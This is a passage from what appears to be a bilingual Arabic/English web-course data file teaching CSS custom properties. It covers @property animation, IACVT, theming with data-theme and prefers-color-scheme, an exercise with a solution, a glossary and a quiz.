    --surface: #0f172a;
    --ink: #f8fafc;
  }
}
:root[data-theme="dark"] {
  color-scheme: dark;
  --surface: #0f172a;
  --ink: #f8fafc;
}`,
          expectedOutput: "مقياس ممتلئ 35% ← عند hover يتحرك بسلاسة إلى 92% خلال 450ms\nسمة داكنة عند تفضيل النظام أو data-theme=\"dark\"",
          explanation: {
            ar: 'تلاحظ دقة الشرط `:root:not([data-theme="light"])` داخل `@media (prefers-color-scheme: dark)`: يحترم تفضيل نظام التشغيل تلقائيًا، لكنه يسمح للمستخدم باختيار الوضع الفاتح يدويًا دون تعارض!',
            en: '`:root:not([data-theme="light"])` respects OS dark mode automatically while still honoring an explicit manual light-mode toggle.',
          },
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "تحديث متغير على `:root` أثناء حركة متكررة (`mousemove`/`scroll`) دون `inherits: false`",
          en: "Animating a high-frequency custom property on `:root` without `inherits: false`",
        },
        body: {
          ar: "بما أن المتغيرات العادية موروثة، فإن تغيير `--mouse-x` على `:root` 60 مرة بالثانية قد يُجبر المتصفح على إعادة حساب أنماط آلاف العناصر الأبناء! ضع المتغير على أقرب حاوية محلية فقط أو سجّله بـ`@property { inherits: false; }`.",
          en: "Mutating an inherited variable on `:root` at 60fps can trigger wide style recalculations across the entire DOM. Scope animated variables to the narrowest element or register them with `@property { inherits: false; }`.",
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "تمرين عملي: شريط تقدم متدرج متحرك بـ`@property` وبطاقة سمة ثنائية",
          en: "Hands-on exercise: animate a gradient progress bar with `@property` and build a dual-theme card",
        },
        prompt: {
          ar: 'سجّل متغيرًا مُنمّطًا `@property --meter` بنوع `"<percentage>"` و`inherits: false` لتحريك خلفية `linear-gradient` بسلاسة من `42%` إلى `88%` عند التمرير (`:hover`) أو التركيز (`:focus-visible`)، واربط ألوان البطاقة بـSemantic Custom Properties قابلة للتبديل بسمة `data-theme="dark"`.',
          en: 'Register `@property --meter` (`syntax: "<percentage>"`, `inherits: false`) to smoothly animate a `linear-gradient` from `42%` to `88%` on `:hover`/`:focus-visible`, paired with `data-theme="dark"` semantic custom properties.',
        },
        requirements: {
          ar: [
            'تعريف `@property --meter` بنوع `"<percentage>"` وقيمة أولية `0%`.',
            "تحريك `--meter` باستخدام `transition: --meter 500ms ease`.",
            'دعم تبديل السمة عبر `[data-theme="dark"]` مع `color-scheme: dark`.',
          ],
          en: [
            'Register `@property --meter` with `syntax: "<percentage>"` and `initial-value: 0%`.',
            "Smoothly interpolate with `transition: --meter 500ms ease`.",
            'Support `[data-theme="dark"]` switching alongside `color-scheme: dark`.',
          ],
        },
        hint: {
          ar: "احترم تفضيل الحركة المخفّضة عبر `@media (prefers-reduced-motion: reduce) { .meter-btn { transition: none; } }`.",
          en: "Respect reduced-motion preferences via `@media (prefers-reduced-motion: reduce) { .meter-btn { transition: none; } }`.",
        },
        solution: {
          language: "CSS",
          code: `@property --meter {\n  syntax: "<percentage>";\n  inherits: false;\n  initial-value: 0%;\n}\n.meter-btn {\n  --meter: 42%;\n  background: linear-gradient(90deg, #1d4ed8 var(--meter), #e2e8f0 0);\n  transition: --meter 500ms ease;\n}\n.meter-btn:is(:hover, :focus-visible) {\n  --meter: 88%;\n}\n@media (prefers-reduced-motion: reduce) {\n  .meter-btn { transition: none; }\n}`,
          explanation: {
            ar: "يتحرك حد التدرج بسلاسة بفضل تعريف نوع `--meter` في `@property`، مع احترام `prefers-reduced-motion`.",
            en: "Typed `@property` enables smooth gradient stop interpolation while honoring `prefers-reduced-motion`.",
          },
        },
      },
    ],
    takeawaysAr: [
      "المتغيرات المخصّصة `--*` حيّة في DOM وتتفاعل مع `@media` و`@container` و`data-theme` وقت التشغيل.",
      "احذر فخ `IACVT`: خطأ نوع قيمة المتغير لا يعود لتصريح fallback سابق بل يقلب الخاصية إلى `unset`.",
      "سجّل المتغيرات المتحركة بـ`@property` (`syntax`, `inherits: false`, `initial-value`) لتحريك التدرجات والألوان والأرقام بـCSS خالصة.",
      'ادمج `prefers-color-scheme` مع `:root:not([data-theme="light"])` و`color-scheme` لبناء نظام سمات متكامل.',
    ],
    takeawaysEn: [
      "CSS Custom Properties (`--*`) are live, DOM-inherited, and reactive at runtime.",
      "Understand `IACVT`: a type mismatch in `var()` does not fall back to an earlier declaration—it computes to `unset`.",
      "Use `@property` (`syntax`, `inherits: false`, `initial-value`) to animate gradients and prevent unnecessary inheritance cost.",
      'Combine `prefers-color-scheme`, `:root:not([data-theme="light"])`, and `color-scheme` for rock-solid theming.',
    ],
    glossary: [
      {
        term: "@property",
        definition: {
          ar: "قاعدة CSS لتسجيل متغير مخصّص بنوع رياضي محدد (`syntax`) وقيمة أولية وتحكم بالإرث، مما يمكّن المتصفح من تحريكه وفحص نوعه.",
          en: "An at-rule registering a typed custom property (`syntax`, `inherits`, `initial-value`) enabling interpolation and type safety.",
        },
      },
      {
        term: "IACVT (Invalid at Computed-Value Time)",
        definition: {
          ar: "حالة يصبح فيها التصريح غير صالح بعد استبدال `var()`، فتؤول الخاصية إلى `unset` بدل العودة لتصريح سابق.",
          en: "When a `var()` substitution yields an invalid type after parse time, forcing the property to compute to `unset` rather than an earlier fallback.",
        },
      },
    ],
    code: `<style>
  @property --meter {
    syntax: "<percentage>";
    inherits: false;
    initial-value: 45%;
  }

  .theme-lab {
    display: grid;
    gap: 1rem;
    font-family: system-ui, sans-serif;
  }

  .theme-panel {
    --surface: #ffffff;
    --ink: #0f172a;
    --muted: #475569;
    --border: #cbd5e1;
    --accent: #1d4ed8;
    color-scheme: light;
    padding: 1.15rem;
    border-radius: 0.85rem;
    background: var(--surface);
    color: var(--ink);
    border: 1px solid var(--border);
  }

  .theme-panel[data-theme="dark"] {
    --surface: #0f172a;
    --ink: #f8fafc;
    --muted: #94a3b8;
    --border: #334155;
    --accent: #38bdf8;
    color-scheme: dark;
  }

  .meter-bar {
    --meter: 45%;
    display: block;
    inline-size: 100%;
    padding: 0.65rem 1rem;
    margin-block-start: 0.75rem;
    border: 1px solid var(--border);
    border-radius: 0.6rem;
    color: #ffffff;
    font: inherit;
    font-weight: 700;
    cursor: pointer;
    text-align: start;
    background: linear-gradient(90deg, var(--accent) var(--meter), #334155 0);
    transition: --meter 500ms ease;
  }
  .meter-bar:is(:hover, :focus-visible) {
    --meter: 90%;
  }
  @media (prefers-reduced-motion: reduce) {
    .meter-bar { transition: none; }
  }
</style>

<div class="theme-lab">
  <section class="theme-panel" data-theme="light">
    <h3 style="margin:0 0 0.25rem;">سمة فاتحة + تدرج متحرك بـ <code>@property</code></h3>
    <p style="margin:0; font-size:0.88rem; color:var(--muted);">مرّر المؤشر أو ركّز على الشريط أدناه لمشاهدة تحريك التدرج من 45% إلى 90% بسلاسة:</p>
    <button type="button" class="meter-bar">تحريك @property --meter (مرّر هنا)</button>
  </section>

  <section class="theme-panel" data-theme="dark">
    <h3 style="margin:0 0 0.25rem;">سمة داكنة (<code>data-theme="dark"</code>)</h3>
    <p style="margin:0; font-size:0.88rem; color:var(--muted);">إعادة تعيين 5 متغيرات دلالية فقط غيّرت المظهر كاملًا دون تكرار قواعد المكوّن:</p>
    <button type="button" class="meter-bar">تحريك @property --meter بالسمة الداكنة</button>
  </section>
</div>`,
    quiz: [
      {
        questionAr:
          "لماذا لا تستطيع CSS تحريك `background: linear-gradient(90deg, blue var(--p), gray 0)` عند تغيير `--p` إلا بعد تسجيله بـ`@property`؟",
        questionEn:
          "Why can CSS only smoothly animate `background: linear-gradient(90deg, blue var(--p), gray 0)` after registering `--p` with `@property`?",
        optionsAr: [
          "لأن `@property` تفعّل JavaScript تلقائيًا.",
          "لأن المتغيرات غير المُسجّلة تُعامل كنص خام بلا نوع، بينما `@property` تُخبر المتصفح بنوع القيمة (`<percentage>`) فيستطيع حساب الاستيفاء السلس بين إطارات الحركة.",
          "لأن `linear-gradient` لا تقبل `var()` بدون `@property`.",
          "لأن `@property` تحوّل التدرج إلى صورة PNG.",
        ],
        optionsEn: [
          "`@property` automatically injects JavaScript.",
          "Unregistered custom properties are opaque token strings; `@property` gives the engine a real type (`<percentage>`) so it can interpolate frame by frame.",
          "`linear-gradient` rejects `var()` without `@property`.",
          "`@property` rasterizes gradients to PNG.",
        ],
        answer: 1,
        explanationAr:
          'تحديد `syntax: "<percentage>"` يمنح محرك الحركة في المتصفح معرفة رياضية بنوع القيمة ليعمل `transition` بسلاسة. أما قبول var() في التدرج فموجود أصلًا؛ المشكلة في الاستيفاء لا في القبول.',
        explanationEn:
          'Declaring `syntax: "<percentage>"` tells the animation engine how to interpolate between start and end values. var() in gradients already works; the problem is interpolation, not acceptance.',
      },
      {
        questionAr:
          "في الشيفرة: `:root { --accent: 20px; } p { color: blue; color: var(--accent); }`، ما اللون النهائي للنص داخل `<p>` بسبب قاعدة **IACVT**؟",
        questionEn:
          "Given `:root { --accent: 20px; } p { color: blue; color: var(--accent); }`, what happens to `<p>`'s text color due to **IACVT**?",
        optionsAr: [
          "يبقى `blue` لأن المتصفح يعود للتصريح السابق.",
          "لا يعود إلى `blue` بل تصبح الخاصية `unset` (يرث لون الأب أو القيمة الأولية) لأن الخطأ لم يُكتشف إلا وقت الحساب بعد إسقاط `color: blue`!",
          "يتحول حجم الخط إلى `20px`.",
          "يتوقف المتصفح عن قراءة بقية ملف CSS.",
        ],
        optionsEn: [
          "It stays `blue` by rewinding to the previous line.",
          "It does NOT fall back to `blue`—`color` becomes `unset` (inherited/initial) because the type error is caught only at computed-value time after `color: blue` was discarded!",
          "Font size changes to `20px`.",
          "The browser stops parsing the stylesheet.",
        ],
        answer: 1,
        explanationAr:
          "تُسمّى هذه القاعدة Invalid at Computed-Value Time (`IACVT`)؛ لأن المتصفح لا يملك وقت التحليل معرفة ما سيعود به `var(--accent)`.",
        explanationEn:
          "Because `var()` is assumed valid at parse time, the earlier `color: blue` is dropped; when `20px` fails at computed-value time, `color` computes to `unset`.",
      },
      {
        questionAr:
          "ما الفائدة الأدائيّة لوضع `inherits: false;` داخل `@property` لمتغير يتغيّر بسرعة أثناء الحركة؟",
        questionEn:
          "What is the performance benefit of setting `inherits: false;` inside `@property` for a rapidly animated variable?",
        optionsAr: [
          "يمنع إعادة حساب الأنماط (`Style Recalculation`) في آلاف العناصر الأبناء التي لا تحتاج ذلك المتغير.",
          "يقلل حجم ملف CSS على القرص.",
          "يلغي الحاجة إلى `initial-value`.",
          "يجبر المتصفح على استخدام الوضع الداكن.",
        ],
        optionsEn: [
          "Prevents cascading style recalculations across descendant DOM nodes that don't use the animated variable.",
          "Shrinks CSS file size on disk.",
          "Removes the need for `initial-value`.",
          "Forces dark mode.",
        ],
        answer: 0,
        explanationAr:
          "إيقاف الإرث يحصر التغيير في العنصر المستهدف وحده بدل إبطال أنماط الشجرة الفرعية كلها في كل إطار.",
        explanationEn:
          "Disabling inheritance restricts invalidation to the target element instead of invalidating the entire subtree every frame.",
      },
      {
        questionAr:
          'لماذا نكتب `:root:not([data-theme="light"])` داخل `@media (prefers-color-scheme: dark)` في نظام السمات؟',
        questionEn:
          'Why write `:root:not([data-theme="light"])` inside `@media (prefers-color-scheme: dark)` in a theme system?',
        optionsAr: [
          "لأن `:root` لا يعمل داخل `@media`.",
          "لكي يُطبّق الوضع الداكن تلقائيًا لمستخدمي النظام الداكن، مع احترام اختيار المستخدم اليدوي للوضع الفاتح إن ضغط زر التبديل.",
          "لمنع عمل الوضع الداكن على الهواتف.",
          "لزيادة أولوية `Specificity` دون سبب.",
        ],
        optionsEn: [
          "`:root` is invalid inside `@media`.",
          'So OS dark-mode users get dark theme by default while an explicit manual light-mode choice (`data-theme="light"`) is still respected.',
          "To disable dark mode on mobile.",
          "To artificially inflate specificity.",
        ],
        answer: 1,
        explanationAr:
          "بهذا النمط نحترم تفضيل نظام التشغيل افتراضيًا ونحترم قرار المستخدم اليدوي متى ما غيّر السمة داخل التطبيق.",
        explanationEn:
          "This cleanly respects OS preferences by default while allowing an explicit user toggle to override them.",
      },
    ],
  },
];
